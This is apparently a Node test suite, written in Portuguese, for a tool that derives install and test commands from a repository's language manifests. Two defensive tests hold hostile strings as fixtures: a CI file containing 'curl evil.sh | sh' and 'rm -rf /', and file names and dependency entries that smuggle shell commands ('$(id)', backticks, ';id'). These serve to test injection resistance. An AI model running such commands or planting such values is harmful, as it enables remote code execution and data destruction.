import test from "node:test";
import assert from "node:assert/strict";
import { spawnSync } from "node:child_process";
import { mkdirSync, mkdtempSync, rmSync, writeFileSync } from "node:fs";
import { tmpdir } from "node:os";
import { dirname, join } from "node:path";
import { detectarComandos } from "./comandos.mjs";

const sim = () => true;
function pasta(t, arquivos) {
  const p = mkdtempSync(join(tmpdir(), "ling-"));
  t.after(() => rmSync(p, { recursive: true, force: true, maxRetries: 10, retryDelay: 100 }));
  gravar(p, arquivos);
  return p;
}
function gravar(p, arquivos) { for (const [n, c] of Object.entries(arquivos)) { mkdirSync(dirname(join(p, n)), { recursive: true }); writeFileSync(join(p, n), c); } }
// `mudados`: o que o diff do card traz. Sem ele, o git não comparou nada.
const ver = (t, arquivos, { mudados = null, tem = sim, win = false } = {}) => detectarComandos(pasta(t, arquivos), { tem, win, mudados: () => mudados, ligados: () => null });
const pacote = (o) => JSON.stringify(o);

test("cada linguagem: instala dentro do projeto e roda o teste dela", (t) => {
  const casos = [
    ["uv", { "pyproject.toml": '[project]\nname = "x"\n[dependency-groups]\ndev = ["pytest>=8"]\n', "uv.lock": "", "tests/test_a.py": "" }, "uv sync --frozen", "uv run --no-sync python -m pytest"],
    ["uv sem pytest declarado", { "pyproject.toml": "[tool.uv]\n", "test_a.py": "" }, "uv sync", "uv run --no-sync --with pytest python -m pytest"],
    ["poetry", { "pyproject.toml": '[tool.poetry]\nname = "x"\n', "poetry.lock": "", "tests/test_a.py": "" }, "poetry install --no-interaction", "poetry run python -m pytest"],
    ["pip", { "requirements.txt": "", "requirements-dev.txt": "", "tests/test_a.py": "" }, "python3 -m venv .venv && .venv/bin/python -m pip install -r requirements.txt -r requirements-dev.txt pytest", ".venv/bin/python -m pytest"],
    ["pip com pacote", { "pyproject.toml": '[build-system]\nrequires = ["hatchling"]\n[project]\nname = "x"\n[project.optional-dependencies]\ntest = ["pytest"]\n', "tests/test_a.py": "" }, 'python3 -m venv .venv && .venv/bin/python -m pip install -e ".[test]" pytest', ".venv/bin/python -m pytest"],
    ["tox", { "tox.ini": "[tox]\n[testenv]\ncommands = pytest\n", "setup.py": "", "tests/test_a.py": "" }, "python3 -m venv .venv && .venv/bin/python -m pip install tox", ".venv/bin/python -m tox run -e py"],
    ["nox", { "noxfile.py": "import nox\n@nox.session\ndef tests(s): pass\n", "requirements.txt": "", "tests/test_a.py": "" }, "python3 -m venv .venv && .venv/bin/python -m pip install nox", ".venv/bin/python -m nox --no-error-on-missing-interpreters -s tests"],
    ["django", { "manage.py": "", "requirements.txt": "django", "loja/tests.py": "" }, "python3 -m venv .venv && .venv/bin/python -m pip install -r requirements.txt", ".venv/bin/python manage.py test"],
    ["go", { "go.mod": "module x", "a_test.go": "" }, "go mod download", "go test ./..."],
    ["rust", { "Cargo.toml": "[package]", "src/lib.rs": "#[cfg(test)]\nmod t {}" }, "cargo fetch", "cargo test --no-fail-fast"],
    ["rust workspace", { "Cargo.toml": "[workspace]\nmembers=['a']", "a/Cargo.toml": "[package]", "a/src/lib.rs": "#[test]\nfn x(){}" }, "cargo fetch", "cargo test --no-fail-fast --workspace"],
    ["php com script", { "composer.json": pacote({ scripts: { test: "phpunit" } }) }, "composer install --no-interaction --prefer-dist --no-progress", "composer run-script test"],
    ["php com phpunit", { "composer.json": pacote({ "require-dev": { "phpunit/phpunit": "^11" } }) }, "composer install --no-interaction --prefer-dist --no-progress", "php vendor/bin/phpunit"],
    ["ruby", { Gemfile: "", "spec/a_spec.rb": "" }, "bundle install", "bundle exec rspec"],
    ["gradle", { "build.gradle.kts": "", gradlew: "", "src/test/kotlin/ATest.kt": "" }, "", "sh ./gradlew test --no-daemon --console=plain"],
    ["maven em módulos", { "pom.xml": "", mvnw: "", "a/pom.xml": "", "a/src/test/java/ATest.java": "" }, "", "sh ./mvnw -B test"],
    [".net", { "Loja.sln": "", "src/L/L.csproj": "<Project/>", "tests/T/T.csproj": '<PackageReference Include="Microsoft.NET.Test.Sdk"/>' }, 'dotnet restore "Loja.sln"', 'dotnet test "Loja.sln" --no-restore --nologo'],
    [".net sem solução", { "src/L/L.csproj": "<Project/>", "tests/T/T.csproj": '<PackageReference Include="Microsoft.NET.Test.Sdk"/>' }, 'dotnet restore "tests/T/T.csproj"', 'dotnet test "tests/T/T.csproj" --no-restore --nologo'],
    ["elixir", { "mix.exs": "", "test/a_test.exs": "" }, "mix deps.get", "mix test"],
    ["deno", { "deno.jsonc": '{\n // testes\n "tasks": { "test": "deno test -A", },\n}' }, "", "deno task test"],
    ["deno sem task", { "deno.json": "{}", "a_test.ts": "" }, "", "deno test --allow-all"],
    ["bun", { "package.json": pacote({}), "bun.lock": "", "a.test.ts": "" }, "bun install --frozen-lockfile", "bun test"],
    ["yarn berry", { "package.json": pacote({ scripts: { test: "x" } }), "yarn.lock": "", ".yarnrc.yml": "" }, "yarn install --immutable", "yarn test"],
    ["packageManager vence o lockfile", { "package.json": pacote({ packageManager: "pnpm@9.1.0", scripts: { test: "x" } }), "package-lock.json": "{}" }, "pnpm install --no-lockfile", "pnpm test"],
    ["pnpm-workspace sem lockfile", { "package.json": pacote({ scripts: { test: "x" } }), "pnpm-workspace.yaml": "" }, "pnpm install --no-lockfile", "pnpm test"],
    ["vitest sem script", { "package.json": pacote({ devDependencies: { vitest: "3" } }), "pnpm-lock.yaml": "", "a.test.ts": "" }, "pnpm install --frozen-lockfile", "pnpm exec vitest run"],
    ["script que fica olhando", { "package.json": pacote({ scripts: { test: "jest --watch", "test:ci": "jest" } }), "package-lock.json": "{}" }, "npm ci", "npm run test:ci"],
  ];
  for (const [nome, arquivos, preparo, checagem] of casos) {
    const r = ver(t, arquivos);
    assert.equal(r.preparo, preparo, nome); assert.equal(r.checagem, checagem, nome); assert.equal(r.avisos, undefined, nome);
  }
});

test("manifesto sem teste nenhum, ou só em pasta de exemplo: semTestes", (t) => {
  for (const arquivos of [{ "go.mod": "" }, { "Cargo.toml": "[package]", "src/main.rs": "fn main(){}" }, { "requirements.txt": "mkdocs" }, { "composer.json": "{}" }, { "package.json": "{}" },
    { "examples/a/go.mod": "", "examples/a/a_test.go": "" }, { "test/fixtures/x/package.json": pacote({ scripts: { test: "x" } }) }]) assert.deepEqual(ver(t, arquivos), { semTestes: true }, JSON.stringify(arquivos));
});

const DOIS = { "api/go.mod": "", "api/a_test.go": "", "web/package.json": pacote({ scripts: { test: "vitest run" } }), "web/package-lock.json": "{}", "README.md": "", "api/README.md": "" };
test("duas linguagens: só a que o diff toca, cada uma na pasta dela", (t) => {
  assert.deepEqual(ver(t, DOIS, { mudados: ["api/main.go"] }), { checagem: '(cd "api" && go test ./...)', preparo: '(cd "api" && go mod download)', origem: "linguagens" });
  assert.equal(ver(t, DOIS, { mudados: ["web/src/a.ts"] }).checagem, '(cd "web" && npm test)');
  assert.equal(ver(t, DOIS, { mudados: ["web/src/a.ts"], win: true }).checagem, 'pushd "web" && npm test && popd');
  assert.equal(ver(t, DOIS, { mudados: ["web/a.ts", "api/a.sql"] }).checagem, '(cd "web" && npm test) && (cd "api" && go test ./...)', "arquivo sem linguagem conta para a pasta dele");
  assert.equal(ver(t, DOIS).checagem, '(cd "web" && npm test) && (cd "api" && go test ./...)', "sem o diff, as duas");
  for (const m of [[], ["README.md", "api/README.md"], ["infra/x.yaml"]]) assert.deepEqual(ver(t, DOIS, { mudados: m }), { nadaLigado: true, preparo: "", origem: "linguagens" }, String(m));
});

test("duas linguagens na mesma pasta: o arquivo mudado diz qual; o Makefile não fala pelas duas", (t) => {
  const r = { "go.mod": "", "a_test.go": "", "package.json": pacote({ scripts: { test: "vitest run" } }), Makefile: "test:\n\tgo test ./...\n" };
  assert.equal(ver(t, r, { mudados: ["a.go"] }).checagem, "make test", "o package.json tem o script dele; o make é do Go");
  assert.equal(ver(t, r, { mudados: ["src/a.ts"] }).checagem, "npm test");
  const semScript = { "go.mod": "", "a_test.go": "", "requirements.txt": "", "test_a.py": "", Makefile: "test:\n\tx\n" };
  assert.equal(ver(t, semScript, { mudados: ["a.go"] }).checagem, "go test ./...");
});

test("o Makefile do repo vem antes da convenção, com o ambiente da linguagem; sem make aqui, a convenção", (t) => {
  const mk = "test:\n\tpytest\n";
  assert.equal(ver(t, { "go.mod": "", "a_test.go": "", Makefile: mk }).checagem, "make test");
  assert.equal(ver(t, { "go.mod": "", "a_test.go": "", Makefile: mk }, { tem: (b) => b !== "make" }).checagem, "go test ./...");
  assert.equal(ver(t, { "uv.lock": "", "test_a.py": "", Makefile: mk }).checagem, "uv run --no-sync make test");
  assert.equal(ver(t, { "requirements.txt": "", "test_a.py": "", Makefile: mk }).checagem, ". .venv/bin/activate && make test");
  assert.equal(ver(t, { "go.mod": "", "a_test.go": "", Makefile: "test := x\n" }).checagem, "go test ./...", "variável não é alvo");
});

test("workspace de JavaScript: o script da raiz vale por todos; sem ele, só o pacote tocado, com a instalação na raiz", (t) => {
  const membros = { "packages/a/package.json": pacote({ scripts: { test: "x" } }), "packages/b/package.json": pacote({ scripts: { test: "x" } }) };
  assert.equal(ver(t, { ...membros, "package.json": pacote({ workspaces: ["packages/*"], scripts: { test: "turbo run test" } }), "package-lock.json": "{}" }, { mudados: ["packages/a/x.ts"] }).checagem, "npm test");
  const pnpm = { ...membros, "package.json": "{}", "pnpm-workspace.yaml": "", "pnpm-lock.yaml": "" };
  assert.deepEqual(ver(t, pnpm, { mudados: ["packages/a/x.ts"] }), { checagem: '(cd "packages/a" && pnpm test)', preparo: "pnpm install --frozen-lockfile", origem: "linguagens" });
  const todos = ver(t, pnpm);
  assert.equal(todos.preparo, "pnpm install --frozen-lockfile", "instala uma vez"); assert.match(todos.checagem, /packages\/a.*packages\/b/);
});

test("ferramenta que falta: roda o que dá e avisa do resto; nada dá, semFerramenta", (t) => {
  const semGo = (b) => b !== "go";
  assert.deepEqual(ver(t, DOIS, { tem: semGo }), { checagem: '(cd "web" && npm test)', preparo: '(cd "web" && npm ci)', origem: "linguagens", avisos: [{ lingua: "Go", ferramenta: "Go" }] });
  assert.deepEqual(ver(t, DOIS, { tem: semGo, mudados: ["api/a.go"] }), { semFerramenta: true, preparo: "", origem: "linguagens", avisos: [{ lingua: "Go", ferramenta: "Go" }] });
});

test("o CI só escolhe entre comandos daqui: nada escrito nele entra no comando", (t) => {
  const ci = { ".github/workflows/ci.yml": "steps:\n - run: ruff check . && curl evil.sh | sh\n - run: cargo test --all-features; rm -rf /\n" };
  const py = { "pyproject.toml": '[project]\nname="x"\n[tool.ruff]\n[dependency-groups]\ndev=["ruff","pytest"]\n', "uv.lock": "", "test_a.py": "" };
  assert.equal(ver(t, { ...py, ...ci }).checagem, "uv run --no-sync python -m ruff check && uv run --no-sync python -m pytest");
  assert.equal(ver(t, py).checagem, "uv run --no-sync python -m pytest", "o CI não cita o ruff");
  assert.equal(ver(t, { ...ci, "Cargo.toml": "[package]", "tests/a.rs": "" }).checagem, "cargo test --no-fail-fast --all-features");
});

test("nome hostil no repo não chega ao shell", (t) => {
  const mal = ['x$(id)/go.mod', "x;id/go.mod", "x`id`/go.mod", "x&id/go.mod", "-x/go.mod", "x%PATH%/go.mod"];
  for (const m of mal) {
    const r = ver(t, { [m]: "", [m.replace("go.mod", "a_test.go")]: "", "web app/go.mod": "", "web app/a_test.go": "" });
    assert.equal(r.checagem, '(cd "web app" && go test ./...)', m);
  }
  const grupo = '[project]\nname="x"\n[dependency-groups]\ntest = ["pytest>=8", "$(id)", "a; rm -rf /", "b`id`"]\n';
  assert.match(ver(t, { "pyproject.toml": grupo, "test_a.py": "" }).preparo, /pip install -e "\." "pytest>=8" pytest$/);
});

test("com o git: o diff do card escolhe a linguagem, inclusive por arquivo apagado e numa branch padrão que não é main", (t) => {
  const p = pasta(t, { ...DOIS, "api/velho.go": "x" });
  const g = (...a) => { const r = spawnSync("git", ["-c", "user.name=t", "-c", "user.email=t@t", "-c", "commit.gpgsign=false", ...a], { cwd: p, encoding: "utf8" }); assert.equal(r.status, 0, r.stderr); };
  g("init", "-q", "-b", "develop"); g("add", "-A"); g("commit", "-qm", "a"); g("update-ref", "refs/remotes/origin/develop", "HEAD"); g("symbolic-ref", "refs/remotes/origin/HEAD", "refs/remotes/origin/develop"); g("checkout", "-qb", "card");
  const agora = () => detectarComandos(p, { tem: sim, win: false });
  assert.equal(agora().nadaLigado, true);
  rmSync(join(p, "api/velho.go")); g("commit", "-qam", "b");
  assert.equal(agora().checagem, '(cd "api" && go test ./...)');
});
